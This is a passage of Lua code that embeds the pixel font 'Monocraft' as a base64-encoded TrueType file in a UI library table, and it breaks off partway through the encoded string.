        Library.UIFontEmbedded = { ["Monocraft"] = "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MxUjNTMVIzUzFQc1MxUHNTMVBzUzFQc1MxUHNTMVFzUzFSM1MxUjNTMVAWh48HjweHh4eHh4eHh4eHh4ePB48HgC0Hh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHgAAAcAAAAAAlgDSAADAAcACwAPABMAFwAbAAARNTMVFTUzFQc1MxUVNTMVFTUzFQc1MxUVNTMVeHh4eHh4eHh4AtB4eHh4eHh4eHh4eHh4eHh4eHh4eAAACwB4AAAB4ANIAAMABwALAA8AEwAXABsAHwAjACcAKwAAATUzFSM1MxUjNTMVFzUzFQc1MxUHNTMVBzUzFQc1MxUHNTMVIzUzFSM1MxUBaHjwePB4eHh4eHh4eHh4eHh48HjweALQeHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eAAABQAAAeACWANIAAMABwALAA8AEwAAEzUzFRU1MxUhNTMVFzUzFSE1MxXweHj+mHjweP2oeALQeHh4eHh4eHh4eHh4AAAFAAD/iAJYAAAAAwAHAAsADwATAAAFNTMVIzUzFSM1MxUjNTMVIzUzFQHgePB48HjwePB4eHh4eHh4eHh4eHgAAgB4AlgBaANIAAMABwAAEzUzFRU1MxV4eHgC0Hh4eHh4AA4AAAAAAlgCWAADAAcACwAPABMAFwAbAB8AIwAnACsALwAzADcAAAE1MxUjNTMVIzUzFRc1MxUHNTMVIzUzFSM1MxUjNTMVFzUzFSE1MxUFNTMVIzUzFSM1MxUjNTMVAWh48HjwePB4eHjwePB48HjweP2oeAFoePB48HjweAHgeHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHgAABAAAAAAAlgDSAADAAcACwAPABMAFwAbAB8AIwAnACsALwAzADcAOwA/AAARNTMVBzUzFRc1MxUjNTMVITUzFQU1MxUhNTMVIzUzFQU1MxUhNTMVBTUzFSE1MxUXNTMVIzUzFSM1MxUjNTMVeHh48HjweP6YeAFoeP4gePB4AWh4/ah4AWh4/ah48HjwePB48HgC0Hh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4AAsAAAAAAlgCWAADAAcACwAPABMAFwAbAB8AIwAnACsAAAE1MxUjNTMVIzUzFRc1MxUhNTMVBzUzFQU1MxUhNTMVFzUzFSM1MxUjNTMVAWh48HjwePB4/ah4eHgBaHj9qHjwePB48HgB4Hh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4ABAAAAAAAlgDSAADAAcACwAPABMAFwAbAB8AIwAnACsALwAzADcAOwA/AAABNTMVBzUzFQc1MxUhNTMVIzUzFRc1MxUjNTMVI